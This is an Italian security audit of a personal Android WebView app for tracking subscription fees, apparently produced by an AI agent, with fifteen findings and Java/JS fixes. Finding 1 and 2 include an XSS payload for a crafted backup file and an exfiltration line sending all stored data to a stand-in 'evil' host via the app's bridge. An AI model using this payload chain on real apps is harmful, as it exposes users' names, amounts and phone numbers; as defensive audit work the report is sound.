# 08 - Audit di sicurezza Android: Quote Abbonamenti

Data: 2026-12-13. Ambito: `android/progetto/` (Java, manifest, build.sh), `android/QuoteAbbonamenti.apk` (versionCode 29, 1.0.29) e `index.html` (uso di `window.Android`).
Metodo: lettura del codice, `aapt dump`, `apksigner verify`, `unzip` dell'APK in `/tmp/claude-0/.../scratchpad/audit-android/apk/`, riproduzione del template vulnerabile con Node (`.../audit-android/poc.js`). Nessun file del progetto è stato modificato. Non c'era un emulatore, quindi nessun test dinamico su WebView reale: i punti marcati CONFERMATO lo sono per analisi statica o riproduzione del template, non per esecuzione sul telefono.

Contesto di rischio: app personale, dati solo locali (nomi, importi, telefoni), nessun permesso INTERNET. Le gravità tengono conto di questo: un attaccante realistico è un file di backup malevolo, un'altra app sullo stesso telefono, o chi ha il telefono in mano.

## Riepilogo

| # | Gravità | Stato | Titolo |
|---|---------|-------|--------|
| 1 | Media | CONFERMATO (statico + PoC template) | XSS da backup importato: `settings.accent` finisce in `innerHTML` e il JS ottiene tutto il Bridge |
| 2 | Media | CONFERMATO | `openUrl`/`shouldOverrideUrlLoading` aprono qualsiasi URI: canale di esfiltrazione e di azioni |
| 3 | Media | CONFERMATO | Il Bridge non ha alcuna separazione: `loadData`/`saveData`/`scheduleAll` senza controlli né autenticazione |
| 4 | Media | CONFERMATO | `allowBackup="true"` senza regole: i dati vanno nel backup Google/trasferimento dispositivo (contraddice "solo sul telefono") |
| 5 | Bassa | CONFERMATO | `setAllowFileAccess(true)` inutile (gli asset funzionano senza) |
| 6 | Bassa | CONFERMATO | `BootReceiver` esportato e senza controllo dell'action |
| 7 | Bassa | CONFERMATO | Notifiche con nomi e importi senza `setVisibility`/`setPublicVersion` (schermata di blocco) |
| 8 | Bassa | CONFERMATO | Dati in chiaro (SharedPreferences + localStorage duplicato), PIN a 4 cifre con hash veloce |
| 9 | Bassa | CONFERMATO | Lettura backup: nessun limite effettivo/controllo (20M caratteri) e doppia copia in memoria |
| 10 | Bassa | CONFERMATO | Sblocco "fail-open" e finestra di 5 minuti `internalLeave` |
| 11 | Info | CONFERMATO | Firma APK: v1+v2+v3 ok, RSA 2048, ma password chiave nel LEGGIMI e chiave non in repo |
| 12 | Info | CONFERMATO | APK non coerente con i sorgenti nel repo; `build.sh` non riproducibile (manca `assets/`) |
| 13 | Info | CONFERMATO | Permessi: `USE_EXACT_ALARM` problematico per Play Store; per sideload ok |
| 14 | Info | CONFERMATO | Bug funzionali con riflesso sulla sicurezza dei dati: snooze perso al riavvio, collisione degli id, `takePending` che consuma prima dell'applicazione |
| 15 | Info | SOSPETTO | `intent:` e altri schemi passati a `ACTION_VIEW` |

Verificato e a posto: nessun permesso INTERNET e nessun cleartext; la WebView non è debuggable; mixed content, universal access e file-from-file hanno i default sicuri (vedi sotto).

---

## Dettaglio

### 1. XSS da backup importato (Media, CONFERMATO)

- Dove: `index.html:719-723` (`migrateTheme`), `index.html:1744` (`THEME_ICON.predefinito(st.accent ...)` inserito con `b.innerHTML`, riga 1746), template alla riga 589 (`stop-color="${accent}"`), import a `index.html:1863-1876`.
- `sanitize()` (`index.html:725`) non valida `settings.accent`, `settings.back`, `settings.theme` né altri campi di `settings`. L'import fa `Object.assign(DEFAULT().settings, j.settings, keep)` e `keep` conserva solo i campi del blocco.
- Scenario: qualcuno ti manda un "backup" `.json` con `"settings":{"accent":"\"/><img src=x onerror=...>"}`. L'importi (`v:1` e `subs` array bastano). La schermata Impostazioni viene ridisegnata subito dopo l'import (e a ogni apertura successiva, perché il valore è salvato) e il template interpola la stringa grezza: PoC in `.../audit-android/poc.js` produce `<stop stop-color=""/><img src=x onerror="...">`. Un `<img>` dentro `<svg>` esce dal contesto SVG nel parser HTML, quindi `onerror` parte. Risultato: JS arbitrario con accesso a `window.Android`.
- Impatto realistico: vedi 2 e 3. Senza INTERNET il JS non può fare `fetch` verso fuori, ma può leggere tutti i dati (`Android.loadData()`) e farli uscire con `Android.openUrl("https://evil/?d=...")`, che apre il browser con l'URL, oppure con `sms:`/`wa.me`. Può anche sovrascrivere i dati, segnare pagamenti e programmare notifiche false. È un attacco che richiede che l'utente importi un file altrui: per questo Media e non Alta.
- Gli altri `innerHTML` usati con dati utente passano da `esc()` (righe 1212, 1523, 1585, 1704, 1713) o da valori validati (`cat` in `sanitize`, riga 1730 area `CATS[...]`): non ho trovato altre iniezioni. Nota: `esc()` (riga 428) non escapa `'`; oggi non è usato in attributi tra apici singoli, ma va ricordato.
- Correzione (JS, `index.html`): validare i colori e rendere `sanitize` una whitelist.
  ```js
  const HEX = /^#[0-9a-fA-F]{6}$/;
  // dentro sanitize(o), prima di return:
  const st = o.settings = isObj(o.settings) ? o.settings : {};
  if (!HEX.test(st.accent)) st.accent = ACCENTS[0][0];
  if (!["tinta", "neutro", "caldo"].includes(st.back)) st.back = "tinta";
  if (!["chiaro", "scuro", "sistema"].includes(st.mode)) st.mode = "sistema";
  if (!THEMES[st.theme]) st.theme = "predefinito";
  ```
  e per difesa in profondità in `THEME_ICON.predefinito` usare `esc(accent)` o il valore già validato. Va chiamata anche dopo il caricamento da `A.loadData()` (già avviene in `load()`, riga 755).
- Aggiungere una Content-Security-Policy nell'`<head>` di `index.html`: `<meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'self' 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; media-src 'self'; base-uri 'none'; form-action 'none'">`. Con `onerror=` inline resta bloccato solo se si rimuove `'unsafe-inline'` dagli script, cosa non fattibile con lo script unico di 2000 righe: la CSP qui riduce poco, la validazione sopra è la vera correzione.

### 2. `openUrl` e `shouldOverrideUrlLoading` aprono qualsiasi URI (Media, CONFERMATO)

- Dove: `Bridge.java:96-98` (`openUrl`), `MainActivity.java:57-64` e `150-164` (`openExternal`).
- `openExternal` costruisce `new Intent(ACTION_VIEW, Uri.parse(url))` per qualunque stringa: `https:` verso un sito attaccante (esfiltrazione, phishing), `sms:`/`tel:`/`mailto:`/`market:`/`geo:`/`file:`/`content:`, ecc. Anche `shouldOverrideUrlLoading` inoltra al browser ogni URL non `file:///android_asset/`.
- Scenario: dopo l'XSS del punto 1 (o un bug futuro) il JS fa `Android.openUrl("https://evil/?d="+btoa(Android.loadData()))`: il dato esce, visibile all'utente solo come apertura del browser.
- Correzione (Java 8 / android-23):
  ```java
  private static boolean isAllowedExternal(String url) {
      if (url == null) return false;
      Uri u = Uri.parse(url);
      String sc = u.getScheme();
      if (sc == null) return false;
      sc = sc.toLowerCase(java.util.Locale.ROOT);
      if (sc.equals("sms") || sc.equals("tel") || sc.equals("mailto")) return true;
      if (sc.equals("https")) {
          String h = u.getHost();
          return h != null && (h.equals("wa.me") || h.equals("api.whatsapp.com"));
      }
      return false;
  }
  ```
  In `openExternal`: `if (!isAllowedExternal(url)) { js("window.toast && window.toast('Link non consentito')"); return; }` e aggiungere `i.addCategory(Intent.CATEGORY_BROWSABLE);`. In `shouldOverrideUrlLoading`: per URL non asset `if (isAllowedExternal(url)) openExternal(url); return true;` (mai lasciar caricare nella WebView). I link dell'app sono solo `https://wa.me/...` e `sms:...` (`index.html:1187-1188`), quindi la whitelist non rompe nulla.

### 3. Superficie del Bridge: nessuna separazione né controllo (Media, CONFERMATO)

Metodi `@JavascriptInterface` (tutti pubblici, nessun controllo del chiamante; `Bridge.java` righe relative):

| Metodo | Riga | Cosa può fare un JS non fidato |
|---|---|---|
| `loadData()` | 44 | legge tutto il database (nomi, importi, telefoni, firma, TWINT) |
| `saveData(json)` | 32 | sovrascrive i dati senza validare né limitare la dimensione |
| `scheduleAll(json)` | 51 | notifiche con testo arbitrario e azioni "ha pagato" che inseriscono pagamenti (`Notifier.java:151-161`, `ActionReceiver.java:15-19`) |
| `takePending()` | 56 | consuma i pagamenti in coda |
| `openUrl(url)` | 96 | vedi 2 |
| `copy(text)` | 101 | scrive negli appunti (può sostituire un IBAN/numero con uno dell'attaccante) |
| `saveFile`/`openFile` | 112/117 | mostrano comunque il selettore SAF: serve l'utente |
| `authenticate`/`hasLock` | 89/84 | lanciano lo sblocco; il risultato torna al JS e il blocco è solo un overlay JS |
| `setPrivacy(false)` | 39 | disattiva la protezione delle anteprime |
| `setBars`, `vibrate`, `isNightMode`, `notificationsAllowed`, `requestNotifications` | | innocui; `setBars` cattura le eccezioni (`Color.parseColor`) |

- Con `minSdk 23` solo i metodi annotati sono esposti (nessun accesso a `getClass`, quindi niente CVE-2012-6636). Bene.
- Il blocco all'avvio è un overlay HTML: i dati sono già nel DOM e `loadData()` funziona senza sblocco. Non è un problema per l'uso normale (la WebView non è raggiungibile da altre app), ma significa che il blocco protegge dall'occhio, non da codice nella WebView. Coerente col modello di minaccia di un'app personale.
- Correzione consigliata, proporzionata: (a) validare lato Java la dimensione di `saveData` (es. `if (json == null || json.length() > 5_000_000) return;`) e verificare che sia JSON valido; (b) limitare `scheduleAll` a testi di lunghezza ragionevole; (c) la correzione vera è prevenire l'esecuzione di JS non fidato (punti 1 e 2). Non serve un token per chiamata: lo stesso JS lo leggerebbe.

### 4. Backup automatico attivo (Media, CONFERMATO)

- Dove: `AndroidManifest.xml:23` (`android:allowBackup="true"`, nessun `fullBackupContent`/`dataExtractionRules`); APK conferma `allowBackup=true`.
- Con targetSdk 34 il backup automatico su Google Drive e il trasferimento tra dispositivi includono `shared_prefs/quote.xml` (tutti i dati, `pinHash`/`pinSalt`) e il localStorage della WebView. Contraddice il testo del LEGGIMI ("I dati restano solo sul telefono") e il backup file volutamente senza i dati di blocco (`index.html:1850-1853`). Ripristinato su un altro telefono, riporta anche PIN e impostazioni di blocco.
- Correzione: con android-23 `aapt` non conosce `android:dataExtractionRules` (API 31): la soluzione compatibile è `android:allowBackup="false"` (riga 23). Se si vuole mantenere il backup, usare `android:fullBackupContent="@xml/backup_rules"` (attributo API 23, disponibile) con un `res/xml/backup_rules.xml` che escluda `sharedpref` `quote.xml` e `domain="root"`/`webview`. L'app ha già l'esportazione manuale, quindi `false` è la scelta più semplice.

### 5. `setAllowFileAccess(true)` inutile (Bassa, CONFERMATO)

- Dove: `MainActivity.java:53`. I file di `file:///android_asset/` e `file:///android_res/` sono sempre accessibili alla WebView, a prescindere da questa impostazione. Tenerla attiva permette a un JS ostile di aprire URL `file://` (ad esempio un iframe verso `file:///data/data/ch.quoteabbonamenti.app/shared_prefs/quote.xml`). Con i default sicuri non può leggerne il contenuto (vedi sotto), quindi oggi non è sfruttabile per leggere, ma non serve.
- Correzione: `s.setAllowFileAccess(false);` (riga 53). Verificare in prova che l'app parta ancora (dovrebbe: gli asset non dipendono da questo flag). Aggiungere per sicurezza `s.setAllowFileAccessFromFileURLs(false); s.setAllowUniversalAccessFromFileURLs(false);` (già default a targetSdk >= 16, resi espliciti).
- Impostazioni verificate: JavaScript attivo (necessario); `setAllowContentAccess(false)` ok; mixed content default `NEVER_ALLOW` per target >= 21 e comunque non c'è INTERNET; nessun `setWebContentsDebuggingEnabled` e nessun `android:debuggable` nell'APK; `setSavePassword`/`setSaveFormData` non rilevanti.

### 6. `BootReceiver` esportato (Bassa, CONFERMATO)

- Dove: `AndroidManifest.xml:39` (`exported="true"`), `BootReceiver.java:8-12`: non controlla `intent.getAction()`.
- Qualsiasi app può inviare un broadcast esplicito al receiver e far ricalcolare tutte le sveglie (`Notifier.reschedule`). Impatto minimo (annulla e riprogramma le stesse sveglie, nessun dato in uscita): per questo Bassa.
- Correzione: `android:exported="false"` (i broadcast di sistema `BOOT_COMPLETED` e `MY_PACKAGE_REPLACED` arrivano comunque) e in `onReceive`: `String a = intent.getAction(); if (!Intent.ACTION_BOOT_COMPLETED.equals(a) && !Intent.ACTION_MY_PACKAGE_REPLACED.equals(a)) return;`.
- `MainActivity` è esportata solo come launcher (necessario), non legge extra dall'intent e non ha `onNewIntent`: nessun problema. `AlarmReceiver` e `ActionReceiver` sono `exported="false"`: un'altra app non può inviare falsi "pagato". I `PendingIntent` sono tutti espliciti (`new Intent(c, X.class)`) e con `FLAG_IMMUTABLE` (`Notifier.java:28`, 51-55, 134, 158, 164, 182): corretto, nessuna manomissione dell'extra `items`.

### 7. Notifiche con dati sensibili sulla schermata di blocco (Bassa, CONFERMATO)

- Dove: `Notifier.java:132-170` (`post`): titolo `Da incassare: CHF ...` e corpo con nomi e importi, nessun `setVisibility` né `setPublicVersion`.
- Su un telefono con blocco schermo e impostazione "mostra tutto" le notifiche rivelano chi ti deve soldi senza sbloccare, mentre l'app chiede l'impronta. Incoerente col livello di protezione dichiarato.
- Correzione (API 21, disponibile in android-23):
  ```java
  Notification pub = builder(c).setSmallIcon(R.drawable.ic_stat)
          .setContentTitle("Quote Abbonamenti").setContentText("Promemoria quote").build();
  b.setVisibility(Notification.VISIBILITY_PRIVATE).setPublicVersion(pub);
  ```
  da inserire prima di `nm.notify(...)` (riga 168).

### 8. Dati in chiaro e PIN debole (Bassa, CONFERMATO)

- `Bridge.java:34` salva il JSON completo in `SharedPreferences("quote", MODE_PRIVATE)`; `index.html:759-760` lo duplica anche in `localStorage` (store LevelDB della WebView). Le due copie hanno lo stesso contenuto. Protette dal sandbox Android e dalla cifratura del telefono; leggibili solo con root, backup (punto 4) o debug.
- PIN a 4 cifre con hash JS (`index.html:1921-1930`, 2000 giri di un hash non crittografico, sale 12 byte): se il file è letto, 10^4 combinazioni si provano all'istante. Impatto basso (la modalità "bio" usa il blocco di sistema, il PIN è un codice di riserva).
- Correzione se serve: usare PBKDF2 con `SubtleCrypto` (`crypto.subtle.deriveBits`, 100k giri) per l'hash; ridurre le copie dei dati (usare solo `A.loadData`/`saveData` in app Android, saltando `localStorage` quando `A` è presente). Non è urgente.
- Log: nessun `Log.*`, `System.out` o `printStackTrace` nei sorgenti, né stringhe di log nel `classes.dex`: nessuna fuga nei log. `catch` vuoti ovunque (nascondono errori, ma non sono un rischio).

### 9. Apertura backup (Bassa, CONFERMATO)

- Dove: `MainActivity.java:262-278`. Legge fino a 20.000.000 caratteri (`sb.length() < 20_000_000`, circa 40 MB in memoria, poi `JSONObject.quote` ne crea una seconda copia e `evaluateJavascript` una terza): su telefoni con poca RAM un file enorme può dare `OutOfMemoryError` (non catturato, dato che `catch (Exception)`) e chiudere l'app. È un blocco dell'app, non un'esecuzione di codice.
- `JSONObject.quote` è corretto per il passaggio a `evaluateJavascript` (escapa `"`, `\`, `</`, controlli): nessuna iniezione dal contenuto del file in questo passaggio. L'iniezione sta nel punto 1.
- Correzione: limite realistico (un backup è pochi MB): `sb.length() < 5_000_000`, e `catch (Throwable t)` oppure `OutOfMemoryError` in più; se il file supera il limite, chiamare `window.onFileOpened('')`. Nel ramo `REQ_OPEN` quando `in == null` c'è un `return` senza avviso al JS (riga 266): aggiungere la chiamata con stringa vuota.
- Salvataggio (`:248-261`): SAF `ACTION_CREATE_DOCUMENT` con scelta dell'utente, scrive solo l'URI restituito: corretto, nessuna scrittura arbitraria. `pendingSaveContent` è tenuto in un campo (perso se l'activity è distrutta mentre il selettore è aperto: bug funzionale lieve).

### 10. Sblocco: comportamento "fail-open" e finestra di 5 minuti (Bassa, CONFERMATO)

- `MainActivity.java:171-174`: se il dispositivo non ha blocco schermo o `createConfirmDeviceCredentialIntent` restituisce `null`, `authResult(true)` sblocca. Il JS evita già la modalità "bio" senza blocco (`hasLock`, `index.html:1912`), quindi è un comportamento voluto, ma va scritto: senza blocco di sistema l'app non protegge nulla.
- `MainActivity.java:86-91`: uscendo con `internalLeave` (WhatsApp, selettore file, permessi) e tornando entro 5 minuti non si richiede lo sblocco. Chi sblocca il telefono e rientra nell'app entro 5 minuti vede i dati. Rischio basso (serve già il telefono sbloccato), accettabile per un'app personale.
- Non usa `BiometricPrompt`/`androidx` (non c'è in android-23); usa `KeyguardManager.createConfirmDeviceCredentialIntent`, che accetta anche PIN/pattern: corretto per minSdk 23. Lo sblocco non è legato a una chiave (nessun `CryptoObject`), quindi è solo una barriera di interfaccia, coerentemente con il punto 3.
- FLAG_SECURE / recents: `MainActivity.java:120-134`. API 33+: `setRecentsScreenshotEnabled(!on)` via riflessione, poi `return` se riesce; altrimenti `FLAG_SECURE`. Corretto per le anteprime recenti; su Android 13+ NON impedisce screenshot, registrazione schermo e condivisione dello schermo (con FLAG_SECURE sì). Scelta di progetto discutibile ma coerente con "nasconde l'anteprima nelle app recenti". Se si vuole bloccare anche gli screenshot basta rimuovere il ramo `>= 33` e usare solo `FLAG_SECURE`. Inoltre `Activity.class.getMethod(...)` è l'API pubblica 33, la riflessione funziona (non è nelle liste di API non SDK).

### 11. Firma dell'APK (Info, CONFERMATO)

`apksigner verify --print-certs`: v1 sì, v2 sì, v3 sì, v4 no; un firmatario `CN=Quote Abbonamenti, C=CH`, RSA 2048, SHA-256 del certificato `adf2669e...a3e6`, SHA384withRSA, valido fino al 2054-04-04. Autofirmato, normale per sideload.
- v1 serve per l'API 23 (minSdk). Su Android <= 8.0 che verificano solo v1 (in pratica l'API 23) esiste la classe di attacchi tipo Janus su APK modificati: richiede però che l'utente installi un APK manipolato, quindi irrilevante per questo uso.
- `LEGGIMI.md` (riga "Chiave di firma") riportava la password del keystore (ora tolta) e `build.sh:29-33` crea il keystore con `$KS_PASS` se manca. Il keystore non è nel repo (bene). Se la chiave venisse pubblicata insieme alla password, chiunque potrebbe firmare un APK che sostituisce l'app installata e leggerne i dati. Correzione: togliere la password dal LEGGIMI, tenere il keystore fuori dal repo e in backup.

### 12. Coerenza APK / sorgenti (Info, CONFERMATO)

- L'`index.html` dentro l'APK differisce da quello del repo alla riga 1847 (APK: "versione 3.5.3", repo: "versione 1.0"). L'APK (versionCode 29) non è stato costruito dall'ultimo `index.html`. Se l'APK viene distribuito, ricostruirlo.
- `build.sh:14` usa `-A assets` ma `android/progetto/assets/` non esiste nel repo (il LEGGIMI dice `assets/www/index.html`): la compilazione non è riproducibile da un clone pulito. Documentare o aggiungere uno step di copia di `index.html` e `tutorial.mp4` in `assets/www/`.

### 13. Permessi (Info, CONFERMATO)

POST_NOTIFICATIONS, RECEIVE_BOOT_COMPLETED, SCHEDULE_EXACT_ALARM (max SDK 32), USE_EXACT_ALARM, VIBRATE: tutti pertinenti e nessun INTERNET/storage/contatti. `USE_EXACT_ALARM` (API 33+) è concesso automaticamente e non revocabile, ma la policy di Google Play lo riserva ad app sveglia/calendario: per la distribuzione su Play Store va rivalutato (usare `SCHEDULE_EXACT_ALARM` e il fallback già presente in `Notifier.java:57-65`). Per l'installazione diretta non c'è problema. `Notifier.setAlarm` cattura `SecurityException` e ricade su `setAndAllowWhileIdle`: corretto.

### 14. Bug con riflesso sull'integrità dei dati (Info, CONFERMATO)

- `Notifier.java:97-99` (`reschedule`) riprogramma solo `schedule`: gli snooze (`s_<ms>`, righe 176-186) vanno persi al riavvio del telefono, e i valori `s_` non sono mai ripuliti se la sveglia non scatta (accumulano nelle preferenze).
- Id notifica `(at / 1000 % 1_000_000)` (riga 102): due notifiche con lo stesso minuto/secondo o a distanza di circa 11,6 giorni condividono id e `requestCode` (righe 158, 164): `FLAG_UPDATE_CURRENT` può far agire il pulsante di una notifica sui dati di un'altra, o una sostituire l'altra. Fix: usare l'indice univoco della voce (`count`) come parte dell'id e inserire `at` nell'action.
- `takePending` (riga 206-209) rimuove i dati prima che il JS li applichi: se la WebView si chiude tra le due cose, i pagamenti segnati dalla notifica sono persi. Fix: tenere `pending` finché il JS non conferma (nuovo metodo `ackPending()`), oppure applicarli lato Java direttamente sui dati salvati.

### 15. Schemi speciali (`intent:`, `javascript:`) (Info, SOSPETTO)

- `intent:` passato a `ACTION_VIEW` da `openExternal`: su alcuni browser (Chrome) può essere interpretato come intent esplicito; non l'ho potuto provare senza dispositivo. La whitelist del punto 2 lo elimina.
- `javascript:` non passa da `shouldOverrideUrlLoading` per `loadUrl` interno; come link nella pagina verrebbe eseguito dalla WebView stessa, ma l'app non ne crea (verificato `grep href`/`location.href` in `index.html:934`: solo se `openUrl` senza Android).
- Navigazioni di sotto-frame verso `file://`: l'overload deprecato `shouldOverrideUrlLoading(WebView, String)` non è garantito per i frame secondari. Con `setAllowFileAccess(false)` (punto 5) il problema sparisce; in più `shouldInterceptRequest` può bloccare tutto ciò che non inizia con `file:///android_asset/`.

---

## Priorità consigliata

1. Validare `settings` in `sanitize()` (punto 1) e whitelist degli URI in `openExternal` (punto 2): sono la catena realistica di attacco.
2. `android:allowBackup="false"` (punto 4) e `setAllowFileAccess(false)` (punto 5): una riga ciascuno.
3. `BootReceiver` non esportato con controllo dell'action (punto 6) e notifiche con visibilità privata (punto 7).
4. Ricostruire l'APK dai sorgenti attuali e togliere la password dal LEGGIMI (punti 11-12).

Cose verificate e senza problemi: componenti esportati (solo launcher e BootReceiver), `PendingIntent` espliciti e immutabili, nessuno spoofing possibile di "ha pagato" da altre app, nessun `Log`, nessun INTERNET, WebView non debuggable, Bridge limitato ai metodi annotati, salvataggio SAF con scelta utente.
